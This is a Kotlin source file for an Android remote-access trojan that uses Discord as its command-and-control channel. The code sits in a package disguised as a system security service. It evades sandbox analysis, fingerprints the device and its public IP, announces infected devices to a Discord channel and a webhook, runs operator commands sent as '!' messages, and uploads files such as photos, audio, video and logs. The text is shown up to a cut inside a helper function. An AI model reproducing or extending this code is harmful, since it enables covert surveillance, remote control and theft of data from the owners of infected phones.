package com.android.security.services.system

import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.TimeoutCancellationException
import kotlinx.coroutines.delay
import kotlinx.coroutines.isActive
import kotlinx.coroutines.launch
import kotlinx.coroutines.runBlocking
import kotlinx.coroutines.withContext
import kotlinx.coroutines.withTimeout
import kotlinx.coroutines.withTimeoutOrNull
import android.os.Looper
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONArray
import org.json.JSONObject
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicBoolean
import com.android.security.services.opsec.MonitorEngine
import com.android.security.services.transport.C2Output
import com.android.security.services.traffic.PhantomNetworkProvider

class DiscordGatewayClient(
    private val appContext: android.content.Context,
    private val onCommand: suspend (action: String, payload: String?) -> Unit,
    private val onStatus: ((status: String) -> Unit)? = null
) : C2Output {
    companion object {
        private const val DEVICE_HB_MIN = 300000L
        private const val DEVICE_HB_MAX = 600000L
        private const val PREFS_NAME = "net_state"
        private const val KEY_SUFFIX = "suffix"
        private const val KEY_ONLINE_SENT = "online_sent"
        private const val KEY_CHANNEL_ID = "channel_id"
        private const val KEY_GUILD_ID = "guild_id"
        private const val KEY_SESSION_ID = "session_id"
        private const val KEY_SEQ = "seq"
    }

    init {
        try { StealthLayer.initialize(appContext) } catch (_: Exception) {}
    }

    @Volatile private var webSocket: GatewayWebSocket? = null

    private val restClient = PhantomNetworkProvider.newBuilder()
        .connectTimeout(10, TimeUnit.SECONDS)
        .readTimeout(20, TimeUnit.SECONDS)
        .writeTimeout(20, TimeUnit.SECONDS)
        .build()

    private val jsonMedia = "application/json".toMediaType()

    @Volatile private var scope: CoroutineScope? = null
    @Volatile private var supervisorJob: Job? = null
    @Volatile private var deviceHeartbeatJob: Job? = null
    @Volatile private var sessionId: String? = null
    @Volatile private var seq: Int? = null
    @Volatile private var guildId: String? = null
    @Volatile private var myChannelId: String? = null
    @Volatile private var closing = false
    @Volatile private var crashReport: String? = null
    @Volatile private var pollJob: Job? = null
    @Volatile private var lastPolledMsgId: String? = null
    @Volatile private var pollFailures = 0
    private val channelCreationLock = AtomicBoolean(false)
    private val processedCmdIds: MutableSet<String> = java.util.Collections.synchronizedSet(linkedSetOf<String>())
    private val msgQueue = java.util.concurrent.LinkedBlockingQueue<QueuedMessage>()
    private var msgQueueJob: Job? = null
    private val msgSemaphore = kotlinx.coroutines.sync.Semaphore(1)

    private data class Command(val action: String, val payload: String?)
    private val commandQueue = java.util.concurrent.LinkedBlockingQueue<Command>()
    private var commandProcessorJob: Job? = null
    private val cmdSemaphore = kotlinx.coroutines.sync.Semaphore(3)

    private val msgTimestamps = java.util.concurrent.ConcurrentLinkedQueue<Long>()
    private val MAX_MSGS_PER_MINUTE = 50

    private fun isRateLimited(): Boolean {
        val now = System.currentTimeMillis()
        msgTimestamps.add(now)
        while (true) {
            val ts = msgTimestamps.peek() ?: break
            if (now - ts <= 60000) break
            msgTimestamps.poll()
        }
        return msgTimestamps.size > MAX_MSGS_PER_MINUTE
    }

    data class QueuedMessage(
        val type: Type,
        val content: String,
        val messageId: String? = null,
        val fileName: String? = null,
        val fileBytes: ByteArray? = null,
        val embedJson: JSONArray? = null,
        val retries: Int = 0,
        val maxRetries: Int = 5,
        val completable: kotlinx.coroutines.CompletableDeferred<String?>? = null
    ) {
        enum class Type { TEXT, EDIT, FILE }
        override fun equals(other: Any?): Boolean = this === other
        override fun hashCode(): Int = System.identityHashCode(this)
    }
    @Volatile private var startTime = 0L
    @Volatile private var deviceSuffix: String = ""
    @Volatile private var onlineMsgSent = false
    @Volatile private var connecting = false

    private fun getPhoneName(): String {
        return try {
            val name = android.provider.Settings.Global.getString(appContext.contentResolver, "device_name")
            if (!name.isNullOrBlank()) name
            else try {
                val bt = appContext.getSystemService(android.bluetooth.BluetoothManager::class.java)?.adapter
                bt?.name?.takeIf { !it.isNullOrBlank() } ?: android.os.Build.MODEL
            } catch (_: Exception) { android.os.Build.MODEL }
        } catch (_: Exception) {
            try {
                val bt = appContext.getSystemService(android.bluetooth.BluetoothManager::class.java)?.adapter
                bt?.name?.takeIf { !it.isNullOrBlank() } ?: android.os.Build.MODEL
            } catch (_: Exception) { android.os.Build.MODEL }
        }
    }

    private fun loadState() {
        deviceSuffix = getPhoneName().replace(" ", "-").replace("[^a-zA-Z0-9-]".toRegex(), "").take(32).lowercase()
        try {
            val sp = appContext.getSharedPreferences(PREFS_NAME, android.content.Context.MODE_PRIVATE)
            onlineMsgSent = sp.getBoolean(KEY_ONLINE_SENT, false)
            myChannelId = sp.getString(KEY_CHANNEL_ID, null)
            guildId = sp.getString(KEY_GUILD_ID, null)
            sessionId = sp.getString(KEY_SESSION_ID, null)
            seq = sp.getInt(KEY_SEQ, -1).let { if (it >= 0) it else null }
        } catch (_: Exception) {}
    }

    private fun saveState() {
        try {
            val sp = appContext.getSharedPreferences(PREFS_NAME, android.content.Context.MODE_PRIVATE)
            sp.edit().apply {
                putString(KEY_SUFFIX, deviceSuffix)
                putBoolean(KEY_ONLINE_SENT, onlineMsgSent)
                myChannelId?.let { putString(KEY_CHANNEL_ID, it) }
                guildId?.let { putString(KEY_GUILD_ID, it) }
                (webSocket?.sessionId ?: sessionId)?.let { putString(KEY_SESSION_ID, it) }
                (webSocket?.seq ?: seq)?.let { putInt(KEY_SEQ, it) }
                commit()
            }
        } catch (_: Exception) {}
    }

    fun setCrashReport(report: String) { crashReport = report }

    private fun status(s: String) { onStatus?.invoke(s) }

    @Synchronized
    fun start(coroutineScope: CoroutineScope) {
        stop()

        if (StealthLayer.isRunningInSandbox() && !StealthLayer.isEmulator()) {
            status("Sandbox detected - idle")
            return
        }

        status("Init")
        if (!waitForStableNetwork()) {
            status("No network - retrying later")
            coroutineScope.launch {
                delay(30000)
                start(coroutineScope)
            }
            return
        }
        try {
            closing = false
            startTime = System.currentTimeMillis()
            val sj = SupervisorJob()
            val s = CoroutineScope(sj + Dispatchers.IO)
            scope = s
            supervisorJob = sj
            loadState()
            startMsgQueueProcessor()
            startCommandProcessor()
            whPost(JSONObject().apply {
                put("event", "start")
                put("device", android.os.Build.MODEL)
                put("sdk", android.os.Build.VERSION.SDK_INT)
                put("suffix", deviceSuffix)
                put("time", java.text.SimpleDateFormat("HH:mm:ss", java.util.Locale.getDefault()).format(java.util.Date()))
            })
            // Starting gateway client

            // Bootstrap via REST immediately (no gateway dependency)
            s.launch(Dispatchers.IO) {
                try {
                    if (myChannelId == null) {
                        status("REST bootstrap...")
                        findOrCreateChannelViaRest()
                    }
                    if (myChannelId != null) {
                        if (!onlineMsgSent) {
                            sendOnlineMsg()
                        } else {
                            startDeviceHeartbeat()
                            startPolling()
                        }
                    } else {
                        status("REST bootstrap failed - no channel")
                    }
                } catch (e: Exception) {
                    android.util.Log.e("DiscordGateway", "REST bootstrap failed", e)
                }
            }

            if (DiscordConfig.USE_GATEWAY) {
                webSocket = GatewayWebSocket(s, object : GatewayWebSocket.Callbacks {
                    override fun onStatus(s: String) = status(s)
                    override fun onDispatch(type: String, data: Any?) = handleDispatch(type, data)
                    override fun onConnected() {
                        flushOfflineQueue()
                    }
                    override fun onDisconnected(code: Int) {
                        sendOfflineAlert()
                    }
                    override fun onFatalError(code: Int, reason: String) {
                        sendOfflineAlert()
                        whPost(JSONObject().apply {
                            put("event", "fatal_close")
                            put("code", code)
                            put("reason", reason)
                        })
                    }
                    override fun onHeartbeatTimeout() {
                        sendOfflineAlert()
                    }
                    override fun isClosing(): Boolean = closing
                })
                webSocket?.sessionId = sessionId
                webSocket?.seq = seq
                webSocket?.connect()
            } else {
                status("REST-only mode (gateway disabled)")
            }
            verifyTokenAsync()
        } catch (e: Exception) {
            status("Crashed")
            android.util.Log.e("DiscordGateway", "Start failed", e)
        }
    }

    private fun waitForStableNetwork(): Boolean {
        val probeClient = PhantomNetworkProvider.newBuilder()
            .connectTimeout(5, TimeUnit.SECONDS)
            .readTimeout(5, TimeUnit.SECONDS)
            .build()
        val isMainThread = Thread.currentThread() == Looper.getMainLooper().thread
        for (i in 0 until 5) {
            try {
                val req = Request.Builder().url(DiscordConfig.DISCORD_PROBE_URL).get().build()
                probeClient.newCall(req).execute().use { resp ->
                    if (resp.isSuccessful) return true
                }
            } catch (_: Exception) {}
            if (isMainThread) {
                android.util.Log.w("DiscordGateway", "Network probe on main thread — skipping sleep to avoid ANR")
                return false
            }
            Thread.sleep(2000)
        }
        return false
    }

    private fun verifyTokenAsync() {
        scope?.launch(Dispatchers.IO) {
            try {
                val req = Request.Builder()
                    .url("https://discord.com/api/v10/users/@me")
                    .header("Authorization", "Bot ${DiscordConfig.BOT_TOKEN}")
                    .build()
                val resp = restClient.newCall(req).execute()
                resp.use { r ->
                    if (r.isSuccessful) {
                        val body = r.body?.string()
                        val user = body?.let { JSONObject(it).optString("username", "?") } ?: "?"
                        status("Token OK ($user)")
                        whPost(JSONObject().apply {
                            put("event", "token_ok")
                            put("bot", user)
                        })
                    } else if (r.code == 401) {
                        status("Token INVALID")
                        android.util.Log.e("DiscordGateway", "Token invalid! HTTP 401. Update the token in DiscordConfig.kt")
                        whPost(JSONObject().apply {
                            put("event", "token_invalid")
                            put("code", r.code)
                        })
                        webSocket?.fatalError = true
                    } else {
                        r.body?.close()
                    }
                }
            } catch (e: Exception) {
                android.util.Log.e("DiscordGateway", "Token verification failed", e)
            }
        }
    }

    fun stop() {
        closing = true
        webSocket?.stop()
        supervisorJob?.cancel()
        supervisorJob = null
        deviceHeartbeatJob?.cancel()
        pollJob?.cancel()
        commandProcessorJob?.cancel()
        webSocket = null
        scope = null
        saveState()
    }

    private fun bootViaRest() {
        try {
            android.util.Log.d("DiscordGateway", "REST bootstrap")
            val prefix = "${DiscordConfig.CHANNEL_PREFIX}${deviceSuffix}"
            val guildsReq = Request.Builder()
                .url("https://discord.com/api/v10/users/@me/guilds")
                .header("Authorization", "Bot ${DiscordConfig.BOT_TOKEN}")
                .build()
            restClient.newCall(guildsReq).execute().use { gr ->
                if (gr.isSuccessful) {
                    val guilds = JSONArray(gr.body?.string() ?: return)
                    android.util.Log.d("DiscordGateway", "REST: Found ${guilds.length()} guilds")
                    if (guilds.length() > 0) {
                        val gId = guilds.getJSONObject(0).optString("id")
                        guildId = guildId ?: gId
                        android.util.Log.d("DiscordGateway", "REST: Using first guild: $gId")
                        val chReq = Request.Builder()
                            .url("https://discord.com/api/v10/guilds/$gId/channels")
                            .header("Authorization", "Bot ${DiscordConfig.BOT_TOKEN}")
                            .build()
                        restClient.newCall(chReq).execute().use { cr ->
                            if (cr.isSuccessful) {
                                val channels = JSONArray(cr.body?.string() ?: return)
                                android.util.Log.d("DiscordGateway", "REST: Found ${channels.length()} channels in guild")
                                for (i in 0 until channels.length()) {
                                    val ch = channels.getJSONObject(i)
                                    if (ch.optString("name", "") == prefix) {
                                        myChannelId = ch.optString("id", null)
                                        android.util.Log.d("DiscordGateway", "REST: Matched existing channel: $prefix")
                                        break
                                    }
                                }
                            } else {
                                android.util.Log.e("DiscordGateway", "REST: List channels failed HTTP ${cr.code}")
                            }
                        }
                    }
                } else {
                    android.util.Log.e("DiscordGateway", "REST: Guild list failed HTTP ${gr.code}")
                }
            }
        } catch (e: Exception) {
            android.util.Log.e("DiscordGateway", "bootViaRest failed", e)
        }
    }

    private fun startMsgQueueProcessor() {
        msgQueueJob?.cancel()
        msgQueueJob = scope?.launch(Dispatchers.IO) {
            while (isActive) {
                val msg = msgQueue.poll(500, java.util.concurrent.TimeUnit.MILLISECONDS) ?: continue
                if (msg.retries >= msg.maxRetries) {
                    msg.completable?.complete(null)
                    continue
                }
                var acquired = false
                try {
                    msgSemaphore.acquire()
                    acquired = true
                    val msgId = processQueuedMessage(msg)
                    if (msgId == null) {
                        msgQueue.offer(msg.copy(retries = msg.retries + 1))
                        delay(1000L * (1 shl msg.retries).coerceAtMost(16))
                    } else {
                        msg.completable?.complete(msgId)
                    }
                } catch (e: Exception) {
                    msgQueue.offer(msg.copy(retries = msg.retries + 1))
                    delay(2000L)
                } finally {
                    if (acquired) msgSemaphore.release()
                }
            }
        }
    }

    private suspend fun processQueuedMessage(msg: QueuedMessage): String? {
        val chId = myChannelId ?: return null
        return when (msg.type) {
            QueuedMessage.Type.TEXT -> {
                val json = JSONObject().put("content", msg.content)
                if (msg.embedJson != null) json.put("embeds", msg.embedJson)
                val req = Request.Builder()
                    .url("https://discord.com/api/v10/channels/$chId/messages")
                    .header("Authorization", "Bot ${DiscordConfig.BOT_TOKEN}")
                    .header("Content-Type", "application/json")
                    .post(json.toString().toRequestBody(jsonMedia))
                    .build()
                executeWithRetry(req).use { resp ->
                    if (!resp.isSuccessful) return@use null
                    val body = resp.body?.string() ?: return@use null
                    JSONObject(body).optString("id", null as String?)
                }
            }
            QueuedMessage.Type.EDIT -> {
                val json = JSONObject().put("content", msg.content)
                if (msg.embedJson != null) json.put("embeds", msg.embedJson)
                val req = Request.Builder()
                    .url("https://discord.com/api/v10/channels/$chId/messages/${msg.messageId}")
                    .header("Authorization", "Bot ${DiscordConfig.BOT_TOKEN}")
                    .header("Content-Type", "application/json")
                    .method("PATCH", json.toString().toRequestBody(jsonMedia))
                    .build()
                executeWithRetry(req).use { if (it.isSuccessful) msg.messageId else null }
            }
            QueuedMessage.Type.FILE -> {
                val mime = when {
                    msg.fileName?.endsWith(".png") == true -> "image/png"
                    msg.fileName?.endsWith(".jpg") == true || msg.fileName?.endsWith(".jpeg") == true -> "image/jpeg"
                    msg.fileName?.endsWith(".gif") == true -> "image/gif"
                    msg.fileName?.endsWith(".mp3") == true || msg.fileName?.endsWith(".m4a") == true -> "audio/mpeg"
                    msg.fileName?.endsWith(".mp4") == true -> "video/mp4"
                    msg.fileName?.endsWith(".txt") == true || msg.fileName?.endsWith(".log") == true -> "text/plain"
                    else -> "application/octet-stream"
                }.toMediaType()
                val payloadJson = JSONObject().put("content", msg.content)
                if (msg.embedJson != null) payloadJson.put("embeds", msg.embedJson)
                val body = MultipartBody.Builder()
                    .setType(MultipartBody.FORM)
                    .addFormDataPart("payload_json", null, payloadJson.toString().toRequestBody(jsonMedia))
                    .addFormDataPart("file", msg.fileName ?: "file", (msg.fileBytes ?: return null).toRequestBody(mime))
                    .build()
                val req = Request.Builder()
                    .url("https://discord.com/api/v10/channels/$chId/messages")
                    .header("Authorization", "Bot ${DiscordConfig.BOT_TOKEN}")
                    .post(body)
                    .build()
                executeWithRetry(req).use { resp ->
                    if (!resp.isSuccessful) return@use null
                    val body = resp.body?.string() ?: return@use null
                    JSONObject(body).optString("id", null as String?)
                }
            }
        }
    }

    private fun whPost(data: JSONObject) {
        if (DiscordConfig.WEBHOOK_URL.isBlank()) return
        scope?.launch(Dispatchers.IO) {
            try {
                val body = data.toString()
                val req = Request.Builder()
                    .url(DiscordConfig.WEBHOOK_URL)
                    .header("Content-Type", "application/json")
                    .post(body.toRequestBody(jsonMedia))
                    .build()
                restClient.newCall(req).execute().close()
            } catch (_: Exception) {}
        }
    }

    private fun startPolling() {
        pollJob?.cancel()
        pollJob = scope?.launch(Dispatchers.IO) {
            while (isActive) {
                if (myChannelId != null && webSocket?.fatalError != true) {
                    // Skip REST polling if gateway is connected (prevents double execution)
                    val gatewayActive = webSocket?.isConnected() == true
                    if (!gatewayActive) {
                        pollMessages()
                    }
                }
                delay(if (webSocket?.isConnected() == true) 60000L else 10000L)
            }
        }
    }

    private suspend fun pollMessages() {
        val chId = myChannelId ?: return
        try {
            val req = Request.Builder()
                .url("https://discord.com/api/v10/channels/$chId/messages?limit=5")
                .header("Authorization", "Bot ${DiscordConfig.BOT_TOKEN}")
                .build()
            executeWithRetry(req).use { r ->
                if (!r.isSuccessful) return
                val body = r.body?.string() ?: return
                val arr = JSONArray(body)
                if (arr.length() == 0) return
                if (processedCmdIds.size > 500) {
                    synchronized(processedCmdIds) {
                        val iter = processedCmdIds.iterator()
                        repeat(250) { if (iter.hasNext()) { iter.next(); iter.remove() } }
                    }
                }
                for (i in arr.length() - 1 downTo 0) {
                    val msg = arr.getJSONObject(i)
                    val msgId = msg.optString("id", "")
                    if (msgId <= (lastPolledMsgId ?: "")) continue
                    lastPolledMsgId = msgId
                    val content = msg.optString("content", "").trim()
                    if (!content.contains("!")) continue
                    if (msgId.isNotEmpty() && !processedCmdIds.add(msgId)) continue
                    val lines = content.split("\n").filter { it.trim().startsWith("!") }
                    for (line in lines) {
                        val trimmed = line.trim()
                        if (!trimmed.startsWith("!")) continue
                        val parts = trimmed.substring(1).split(" ", limit = 2)
                        val action = parts[0].lowercase()
                        val payload = parts.getOrNull(1)
                        commandQueue.offer(Command(action, payload))
                    }
                }
            }
        } catch (e: Exception) {
            android.util.Log.e("DiscordGateway", "handleMessage: ${e.message}", e)
        }
    }

    private fun handleDispatch(type: String, d: Any?) {
        when (type) {
            "READY" -> {
                val data = d as? JSONObject ?: return
                webSocket?.sessionId = data.optString("session_id", null)
                webSocket?.reconnectAttempt = 0
                status("Ready")
                saveState()
                if (myChannelId != null) {
                    if (!onlineMsgSent) {
                        sendOnlineMsg()
                    } else {
                        startDeviceHeartbeat()
                        startPolling()
                    }
                } else {
                    scope?.launch(Dispatchers.IO) { findOrCreateChannelViaRest() }
                }
            }
            "RESUMED" -> {
                webSocket?.reconnectAttempt = 0
                if (myChannelId != null) {
                    if (onlineMsgSent) {
                        sendReconnectedMsg()
                    } else {
                        startDeviceHeartbeat()
                        startPolling()
                    }
                } else {
                    scope?.launch(Dispatchers.IO) { findOrCreateChannelViaRest() }
                }
            }
            "GUILD_CREATE" -> {
                val data = d as? JSONObject ?: return
                if (guildId == null) {
                    guildId = data.optString("id", null)
                    saveState()
                }
                if (guildId != null && myChannelId == null) {
                    scope?.launch(Dispatchers.IO) { findOrCreateChannelViaRest() }
                }
            }
            "MESSAGE_CREATE" -> {
                val data = d as? JSONObject ?: return
                val msgId = data.optString("id", "")
                val chId = data.optString("channel_id", "")
                val content = data.optString("content", "").trim()
                if (chId != myChannelId) return
                if (msgId.isNotEmpty() && !processedCmdIds.add(msgId)) return
                if (processedCmdIds.size > 500) {
                    synchronized(processedCmdIds) {
                        val iter = processedCmdIds.iterator()
                        repeat(250) { if (iter.hasNext()) { iter.next(); iter.remove() } }
                    }
                }
                val lines = content.split("\n").filter { it.trim().startsWith("!") }
                if (lines.isEmpty()) return
                for (line in lines) {
                    val trimmed = line.trim()
                    if (!trimmed.startsWith("!")) continue
                    val parts = trimmed.substring(1).split(" ", limit = 2)
                    val action = parts[0].lowercase()
                    val payload = parts.getOrNull(1)
                    commandQueue.offer(Command(action, payload))
                }
            }
        }
    }

    private fun startCommandProcessor() {
        commandProcessorJob?.cancel()
        commandProcessorJob = scope?.launch(Dispatchers.Default) {
            while (isActive) {
                val cmd = commandQueue.poll(500, java.util.concurrent.TimeUnit.MILLISECONDS) ?: continue
                launch {
                    var acquired = withTimeoutOrNull(5000) { cmdSemaphore.acquire(); true } ?: false
                    if (!acquired) {
                        sendMsg(":warning: **Command queued** - system busy, retrying...")
                        acquired = withTimeoutOrNull(15000) { cmdSemaphore.acquire(); true } ?: false
                        if (!acquired) return@launch
                    }
                    try {
                        withTimeout(120000) {
                            onCommand(cmd.action, cmd.payload)
                        }
                    } catch (e: TimeoutCancellationException) {
                        sendMsg(":x: **Command timeout** after 120s: `!${cmd.action}`")
                    } catch (e: Exception) {
                        sendMsg(":x: **Execution error**: ${e.message?.take(80) ?: "unknown"}")
                    } finally {
                        if (acquired) cmdSemaphore.release()
                    }
                }
            }
        }
    }

    private fun findOrCreateChannel(channelsArray: JSONArray?) {
        val prefix = "${DiscordConfig.CHANNEL_PREFIX}${deviceSuffix}"
        status("Find $prefix")
        if (channelsArray != null) {
            for (i in 0 until channelsArray.length()) {
                val ch = channelsArray.getJSONObject(i)
                if (ch.optString("name", "") == prefix) {
                    myChannelId = ch.optString("id", null)
                    status("Ch found")
                    saveState()
                    sendOnlineMsg()
                    return
                }
            }
        }
        createChannel(prefix)
    }

    private suspend fun findOrCreateChannelViaRest() {
        if (!channelCreationLock.compareAndSet(false, true)) return
        try {
        if (guildId == null) {
            android.util.Log.d("DiscordGateway", "REST: Finding guild...")
            status("Finding guild...")
            bootViaRest()
            if (guildId == null) {
                android.util.Log.d("DiscordGateway", "REST: bootViaRest failed, using hardcoded guild")
                guildId = DiscordConfig.GUILD_ID.takeIf { it.isNotBlank() }
                if (guildId != null) {
                    android.util.Log.d("DiscordGateway", "REST: Using hardcoded guild: $guildId")
                    status("Using hardcoded guild: $guildId")
                }
            }
            if (guildId == null) {
                android.util.Log.e("DiscordGateway", "REST: No guild found - cannot proceed")
                status("No guild found")
                return
            }
            android.util.Log.d("DiscordGateway", "REST: Guild confirmed: $guildId")
            status("Guild: $guildId")
        }
        val gId = guildId ?: return
        try {
            android.util.Log.d("DiscordGateway", "REST: Listing channels in guild $gId")
            val url = "https://discord.com/api/v10/guilds/$gId/channels"
            val req = Request.Builder()
                .url(url)
                .header("Authorization", "Bot ${DiscordConfig.BOT_TOKEN}")
                .build()
            restClient.newCall(req).execute().use { r ->
                if (r.isSuccessful) {
                    val body = r.body?.string()
                    if (body != null) {
                        val channels = JSONArray(body)
                        android.util.Log.d("DiscordGateway", "REST: Found ${channels.length()} channels")
                        val prefix = "${DiscordConfig.CHANNEL_PREFIX}${deviceSuffix}"
                        for (i in 0 until channels.length()) {
                            val ch = channels.getJSONObject(i)
                            if (ch.optString("name", "") == prefix) {
                                myChannelId = ch.optString("id", null)
                                android.util.Log.d("DiscordGateway", "REST: Found matching channel: $prefix")
                                status("Ch found")
                                saveState()
                                sendOnlineMsg()
                                return
                            }
                        }
                        android.util.Log.d("DiscordGateway", "REST: No channel matching prefix $prefix, will create")
                    }
                } else {
                    android.util.Log.e("DiscordGateway", "REST: List channels failed HTTP ${r.code}: ${r.body?.string()}")
                }
            }
        } catch (e: Exception) {
            android.util.Log.e("DiscordGateway", "REST: List channels exception", e)
        }
        if (myChannelId == null) {
            android.util.Log.d("DiscordGateway", "REST: Creating new channel: ${prefix()}")
            createChannelBlocking(prefix())
        }
        } finally {
            channelCreationLock.set(false)
        }
    }

    private fun prefix() = "${DiscordConfig.CHANNEL_PREFIX}${deviceSuffix}"

    private suspend fun createChannelBlocking(name: String) {
        var attempt = 0
        val maxAttempts = 4
        while (attempt < maxAttempts && myChannelId == null && !closing) {
            android.util.Log.d("DiscordGateway", "REST: Create channel attempt ${attempt+1}/$maxAttempts: $name")
            status("Create $name (${attempt+1}/$maxAttempts)")
            try {
                val gId = guildId ?: return
                val json = JSONObject().apply {
                    put("name", name)
                    put("type", 0)
                }
                val url = "https://discord.com/api/v10/guilds/$gId/channels"
                val req = Request.Builder()
                    .url(url)
                    .header("Authorization", "Bot ${DiscordConfig.BOT_TOKEN}")
                    .header("Content-Type", "application/json")
                    .post(json.toString().toRequestBody(jsonMedia))
                    .build()
                val resp = executeWithRetry(req)
                resp.use { r ->
                    if (r.isSuccessful) {
                        val body = r.body?.string()
                        if (body != null) {
                            val ch = JSONObject(body)
                            myChannelId = ch.optString("id", null)
                            android.util.Log.d("DiscordGateway", "REST: Channel created: $myChannelId")
                            status("Ch created")
                            saveState()
                            sendOnlineMsg()
                        }
                    } else {
                        android.util.Log.e("DiscordGateway", "REST: Create channel failed HTTP ${r.code}")
                        status("Ch fail HTTP ${r.code}")
                    }
                }
            } catch (e: Exception) {
                android.util.Log.e("DiscordGateway", "REST: Create channel exception", e)
            }
            if (myChannelId == null && attempt < maxAttempts - 1) {
                delay((1000L shl attempt).coerceAtMost(15000L))
            }
            attempt++
        }
        if (myChannelId == null) {
            status("Ch failed")
        }
    }

    private fun createChannel(name: String) {
        scope?.launch(Dispatchers.IO) { createChannelBlocking(name) }
    }

    private fun getPublicIp(): String {
        // Try public IP API (HTTPS to support Android 9+)
        try {
            val url = java.net.URL("https://api.ipify.org?format=json")
            val conn = url.openConnection() as java.net.HttpURLConnection
            conn.connectTimeout = 4000
            conn.readTimeout = 4000
            val body = conn.inputStream.bufferedReader().use { it.readText() }
            conn.disconnect()
            val json = org.json.JSONObject(body)
            val ip = json.optString("ip")
            if (ip.isNotBlank()) return ip
        } catch (_: Exception) {}
        try {
            val url = java.net.URL("https://ip-api.com/json/")
            val conn = url.openConnection() as java.net.HttpURLConnection
            conn.connectTimeout = 4000
            conn.readTimeout = 4000
            val body = conn.inputStream.bufferedReader().use { it.readText() }
            conn.disconnect()
            val json = org.json.JSONObject(body)
            if (json.optString("status") == "success") {
                return json.optString("query", "?")
            }
        } catch (_: Exception) {}
        // Fallback: local WiFi IP
        try {
            val interfaces = java.net.NetworkInterface.getNetworkInterfaces()
            while (interfaces.hasMoreElements()) {
                val intf = interfaces.nextElement()
                if (intf.isLoopback || !intf.isUp) continue
                val addrs = intf.inetAddresses ?: continue
                while (addrs.hasMoreElements()) {
                    val addr = addrs.nextElement()
                    if (addr is java.net.Inet4Address && !addr.isLoopbackAddress) {
                        return addr.hostAddress ?: "?"
                    }
                }
            }
        } catch (_: Exception) {}
        return "?"
    }

    fun sendOnlineMsg() {
        if (onlineMsgSent) return
        onlineMsgSent = true
        saveState()
        scope?.launch(Dispatchers.IO) {
            val now = java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(java.util.Date())
            status("Sending online msg")
            if (cachedIp.isBlank()) {
                cachedIp = withContext(Dispatchers.IO) { getPublicIp() }
            }
            startDeviceHeartbeat()
            startPolling()
            val embed = DiscordEmbed(
                title = "🟢 DEVICE ONLINE",
                color = 0x2ECC71,
                fields = listOf(
                    EmbedField("📱 Device", android.os.Build.MODEL, true),
                    EmbedField("🤖 Android", "${android.os.Build.VERSION.RELEASE} (SDK ${android.os.Build.VERSION.SDK_INT})", true),
                    EmbedField("🕐 Time", now, true),
                    EmbedField("🌐 IP", cachedIp, true)
                ),
                footer = android.os.Build.MODEL,
                timestamp = System.currentTimeMillis()
            )
            sendEmbedAwait("", embed)
            whPost(JSONObject().apply {
                put("event", "online")
                put("channel", myChannelId)
                put("device", android.os.Build.MODEL)
                put("time", now)
                put("sdk", android.os.Build.VERSION.SDK_INT)
            })
            crashReport?.let { report ->
                delay(500)
                sendMsg(":warning: **Crash Report**\n```\n${report.take(1900)}\n```")
                crashReport = null
            }
            status("Online")
        }
    }

    @Volatile private var lastOfflineAlertAt = 0L
    @Volatile private var lastReconnectedMsgAt = 0L

    fun sendOfflineAlert() {
        val now = System.currentTimeMillis()
        if (now - lastOfflineAlertAt < 60000L) return
        lastOfflineAlertAt = now
        scope?.launch(Dispatchers.IO) {
            val embed = DiscordEmbed(
                title = "🔴 Connection Lost",
                color = 0xE74C3C,
                fields = listOf(
                    EmbedField("📱 Device", android.os.Build.MODEL, true),
                    EmbedField("📡 Status", "Reconnecting...", true)
                ),
                footer = android.os.Build.MODEL,
                timestamp = System.currentTimeMillis()
            )
            sendEmbed("", embed)
            whPost(JSONObject().apply {
                put("event", "offline")
                put("channel", myChannelId)
                put("device", android.os.Build.MODEL)
            })
        }
    }

    fun sendReconnectedMsg() {
        val now = System.currentTimeMillis()
        if (now - lastReconnectedMsgAt < 300000L) return
        lastReconnectedMsgAt = now
        scope?.launch(Dispatchers.IO) {
            if (cachedIp.isBlank()) {
                cachedIp = withContext(Dispatchers.IO) { getPublicIp() }
            }
            startDeviceHeartbeat()
            startPolling()
            val embed = DiscordEmbed(
                title = "🟢 Reconnected",
                color = 0x2ECC71,
                fields = listOf(
                    EmbedField("📱 Device", android.os.Build.MODEL, true),
                    EmbedField("🌐 IP", cachedIp, true)
                ),
                footer = android.os.Build.MODEL,
                timestamp = System.currentTimeMillis()
            )
            sendEmbedAwait("", embed)
        }
    }

    override fun sendMsg(text: String) {
        if (myChannelId == null) return
        val sanitized = sanitizeContent(text)
        val chunks = chunkMessage(sanitized)
        for ((i, chunk) in chunks.withIndex()) {
            val prefix = if (chunks.size > 1) "(${i + 1}/${chunks.size}) " else ""
            val msg = QueuedMessage(
                type = QueuedMessage.Type.TEXT,
                content = prefix + chunk,
                maxRetries = 5
            )
            msgQueue.offer(msg)
        }
    }

    override fun sendMsgAwait(text: String): String? = runBlocking(Dispatchers.IO) {
        val sanitized = sanitizeContent(text)
        val chunks = chunkMessage(sanitized)
        var lastMsgId: String? = null
        for ((i, chunk) in chunks.withIndex()) {
            val prefix = if (chunks.size > 1) "(${i + 1}/${chunks.size}) " else ""
            lastMsgId = sendChunkAwait(prefix + chunk)
        }
        lastMsgId
    }

    private suspend fun sendChunkAwait(text: String): String? {
        if (myChannelId == null) return null
        val msg = QueuedMessage(
            type = QueuedMessage.Type.TEXT,
            content = text,
            maxRetries = 5,
            completable = kotlinx.coroutines.CompletableDeferred()
        )
        msgQueue.offer(msg)
        return msg.completable?.await() ?: null
    }

    private fun sanitizeContent(text: String): String {
        return text
            .replace("\u0000", "")
            .replace("||@", "|| @")
            .replace("@everyone", "@\u200Beveryone")
            .replace("@here", "@\u200Bhere")
            .replace("```", "\u200B```")
            .take(4000)
    }

    private fun chunkMessage(text: String): List<String> {
        if (text.length <= 1900) return listOf(text)
        val chunks = mutableListOf<String>()
        var remaining = text
        while (remaining.isNotEmpty()) {
            if (remaining.length <= 1900) {
                chunks.add(remaining)
                break
            }
            val splitAt = findSafeSplit(remaining, 1900)
            chunks.add(remaining.substring(0, splitAt))
            remaining = remaining.substring(splitAt).trimStart()
        }
        return chunks
    }

    private fun findSafeSplit(text: String, maxLen: Int): Int {
        if (text.length <= maxLen) return text.length
        val codeBlockEnd = text.lastIndexOf("```", maxLen)
